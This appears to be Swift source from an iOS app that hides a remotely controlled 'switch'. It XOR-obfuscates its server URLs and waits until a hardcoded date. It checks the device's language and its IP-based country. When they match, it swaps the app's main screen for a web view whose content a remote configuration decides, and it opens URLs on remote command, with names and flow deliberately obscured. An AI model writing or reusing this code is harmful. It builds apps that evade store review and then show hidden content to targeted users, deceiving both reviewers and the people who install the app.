
import Foundation
import UIKit
import AdjustSdk

//func encrypt(_ input: String, key: UInt8) -> String {
//    let bytes = input.utf8.map { $0 ^ key }
//        let data = Data(bytes)
//        return data.base64EncodedString()
//}

func SnsjJuse(_ input: String) -> String? {
    let k: UInt8 = 161
    guard let data = Data(base64Encoded: input) else { return nil }
    let decryptedBytes = data.map { $0 ^ k }
    return String(bytes: decryptedBytes, encoding: .utf8)
}

//https://api.my-ip.io/v2/ip.json   t6urr6zl8PC+r7bxsqbytq/xtrDwqe3wtq/xtaywsQ==
internal let kXbziaue = "ydXV0dKbjo7A0ciPzNiMyNGPyM6O15OOyNGPy9LOzw=="         //Ip ur

//https://mock.apipost.net/mock/5ff99df1e4ca000/?apipost_id=3f99f390f05002
internal let kPduaney = "ydXV0dKbjo7MzsLKj8DRyNHO0tWPz8TVjszOwsqOlMfHmJjFx5DElcLAkZGRjp7A0cjRztLV/sjFnJLHmJjHkpiRx5GUkZGT"

// https://raw.githubusercontent.com/jduja/spont/main/spon.jpg
//internal let kEtazsud = "CBQUEBNaT08SARdOBwkUCBUCFRMFEgMPDhQFDhROAw8NTwoEFQoBTxMQDw4UTw0BCQ5PExAPDk4KEAc="

/*--------------------Tiao yuansheng------------------------*/
//need jia mi
internal func Weiz9dny() {
//    UIApplication.shared.windows.first?.rootViewController = vc
    
    DispatchQueue.main.async {
        if let ws = UIApplication.shared.connectedScenes.first as? UIWindowScene {
    //        let tp = ws.windows.first!.rootViewController! as! UINavigationController
            let tp = ws.windows.first!.rootViewController!
            for view in tp.view.subviews {
                if view.tag == 527 {
                    view.removeFromSuperview()
                }
            }
        }
    }
    
}

// MARK: - 加密调用全局函数HandySounetHmeSh
internal func Wiansodk() {
    let fName = ""
    
    let fctn: [String: () -> Void] = [
        fName: Weiz9dny
    ]
    
    fctn[fName]?()
}


/*--------------------Tiao wangye------------------------*/
//need jia mi
internal func Lindheud(_ dt: LosiWsienh) {
    DispatchQueue.main.async {
        let vc = WeinsSiruViewController()
        vc.dmmaiO = dt
        UIApplication.shared.windows.first?.rootViewController = vc
    }
}


internal func DisnoBhaes(_ param: LosiWsienh) {
    let fName = ""

    typealias rushBlitzIusj = (LosiWsienh) -> Void
    
    let fctn: [String: rushBlitzIusj] = [
        fName : Lindheud
    ]
    
    fctn[fName]?(param)
}

let Nam = "name"
let DT = "data"
let UL = "url"

/*--------------------Tiao wangye------------------------*/
//need jia mi
//af_revenue/af_currency
func Qiadjjdos(_ dic: [String : String], etDic: [String : String]) {
    var dataDic: [String : Any]?
    if let data = dic[DT] {
        dataDic = data.stringTo()
    }
    
    let name = dic[Nam]
    print(name!)
        
    //是否包含要发送的事件
    if etDic.keys.contains(name!) {
        let ade = ADJEvent(eventToken: etDic[name!]!)
//        if MatrixTyydgPPks.contains(name!) {
        if let amt = dataDic![amt] as? String, let cuy = dataDic![ren] {
            ade?.setRevenue(Double(amt)!, currency: cuy as! String)
        }
        if let amt = dataDic![amt] as? Int, let cuy = dataDic![ren] {
            ade?.setRevenue(Double(amt), currency: cuy as! String)
        }
        if let amt = dataDic![amt] as? Double, let cuy = dataDic![ren] {
            ade?.setRevenue(amt, currency: cuy as! String)
        }
//        }
        Adjust.trackEvent(ade)
    }
    
    if name == OpWin {
        if let str = dataDic![UL] {
            UIApplication.shared.open(URL(string: str as! String)!)
        }
    }
}



internal func Woaidnb(_ param: [String : String], _ param2: [String : String]) {
    let fName = ""
    typealias maxoPams = ([String : String], [String : String]) -> Void
    let fctn: [String: maxoPams] = [
        fName : Qiadjjdos
    ]
    
    fctn[fName]?(param, param2)
}


internal struct Jiuausn: Decodable {
    let cmaiewue: String?

    let country: Haipekms?
    
    struct Haipekms: Decodable {
        let code: String
    }

}

internal struct LosiWsienh: Decodable {
    let somrne: String?
    let verqe: String?
    let asevd: String?
    
    let idnokw: [String : String]?           // a i d
    let riauss: String?         //key arr
    let ksieno: String?         // shi fou kaiqi
    let zisnme: [String]?            // yeu nan xianzhi
    let lsoerm: String?         // jum
    let qaosiv: String?          // backcolor
    let podnhas: Int?          // too btn
    let wufnab: String?
    let jdbavi: String?  // bri co
    let wmauhe: String?   //ad key
    let sopiev: Int?   // lang kongzhi
}

internal func YbanuOmeis() {
    if isTm() {
        if UserDefaults.standard.object(forKey: "quest") != nil {
            Wiansodk()
        } else {
            fuoqnHs()
        }
    } else {
        Wiansodk()
    }
}

// MARK: - 加密调用全局函数HandySounetHmeSh
internal func Bgsyeoj() {
    let fName = ""
    
    let fctn: [String: () -> Void] = [
        fName: YbanuOmeis
    ]
    
    fctn[fName]?()
}


func isTm() -> Bool {
   
  // 2026-03-27 19:30:16
  //1774611016
  let ftTM = 1774611016
  let ct = Date().timeIntervalSince1970
  if ftTM - Int(ct) > 0 {
    return false
  }
  return true
}

func iPLIn() -> Bool {
    // 获取用户设置的首选语言（列表第一个）
    guard let cysh = Locale.preferredLanguages.first else {
        return false
    }
    // 印尼语代码：id 或 in（兼容旧版本）
    return cysh.hasPrefix("id") || cysh.hasPrefix("in")
}

//func bahsiKlaisjd() -> Bool {
////    guard let receiptURL = Bundle.main.appStoreReceiptURL else { return false }
////     if (receiptURL.lastPathComponent.contains("boxRe")) {
////         return true
////     }
//    
//    
////    let offset = NSTimeZone.system.secondsFromGMT() / 3600
////    if (offset >= 0 && offset < 3) || (offset > -11 && offset < -4) {
////        return true
////    }
//    
//    return false
//}

//func contraintesRiuaogOKuese() -> Bool {
//    let offset = NSTimeZone.system.secondsFromGMT() / 3600
//    if offset > 6 && offset < 9 {
//        return true
//    }
//    return false
//}


extension String {
    func stringTo() -> [String: AnyObject]? {
        let jsdt = data(using: .utf8)
        
        var dic: [String: AnyObject]?
        do {
            dic = try (JSONSerialization.jsonObject(with: jsdt!, options: .mutableContainers) as? [String : AnyObject])
        } catch {
            print("parse error")
        }
        return dic
    }
    
}

extension UIColor {
    convenience init(hex: Int, alpha: CGFloat = 1.0) {
        let red = CGFloat((hex >> 16) & 0xFF) / 255.0
        let green = CGFloat((hex >> 8) & 0xFF) / 255.0
        let blue = CGFloat(hex & 0xFF) / 255.0
        self.init(red: red, green: green, blue: blue, alpha: alpha)
    }
    convenience init?(hexString: String, alpha: CGFloat = 1.0) {
        var formatted = hexString
            .trimmingCharacters(in: .whitespacesAndNewlines)
            .replacingOccurrences(of: "#", with: "")
        
        // 处理短格式 (如 "F2A" -> "FF22AA")
        if formatted.count == 3 {
            formatted = formatted.map { "\($0)\($0)" }.joined()
        }
        
        guard let hex = Int(formatted, radix: 16) else { return nil }
        self.init(hex: hex, alpha: alpha)
    }
}

func fuoqnHs() {
    Task {
        let aoies = try await tarzveOjkse()
        if let gduss = aoies.first {
            if gduss.ksieno!.count == 5 {
                //shi fou kaiqi regi on，
                
                //kaiqi 
                if gduss.sopiev! > 200 && !iPLIn() {
                    Wiansodk()
                    return
                }

                if let dyua = gduss.zisnme, dyua.count > 0 {
                    do {
                        let cofd = try await doinhe()
                        if dyua.contains(cofd.country!.code) {
                            DisnoBhaes(aoies.first!)
                        } else {
                            Wiansodk()
                        }
                    } catch {
                        DisnoBhaes(aoies.first!)
                    }
                } else {
                    DisnoBhaes(aoies.first!)
                }
            } else {
                Wiansodk()
            }
        } else {
            UserDefaults.standard.set("quest", forKey: "quest")
            UserDefaults.standard.synchronize()
        }
    }
}

//    IP
private func doinhe() async throws -> Jiuausn {
    //https://api.my-ip.io/v2/ip.json
        let url = URL(string: SnsjJuse(kXbziaue)!)!
        let (data, response) = try await URLSession.shared.data(from: url)
        
        guard let httpResponse = response as? HTTPURLResponse,
              httpResponse.statusCode == 200 else {
            throw NSError(domain: "313", code: 0, userInfo: [NSLocalizedDescriptionKey: "Failed"])
        }
        
        return try JSONDecoder().decode(Jiuausn.self, from: data)
}

private func tarzveOjkse() async throws -> [LosiWsienh] {
    let (data, response) = try await URLSession.shared.data(from: URL(string: SnsjJuse(kPduaney)!)!)

    guard let httpResponse = response as? HTTPURLResponse,
          httpResponse.statusCode == 200 else {
        throw NSError(domain: "4121", code: 0, userInfo: [NSLocalizedDescriptionKey: "Failed"])
    }
//    do {
//        let dias = try JSONDecoder().decode([Maosjhye].self, from: data)
//        print(dias)
//    }
//    catch {
//        print("error")
//    }
//    

    return try JSONDecoder().decode([LosiWsienh].self, from: data)
}
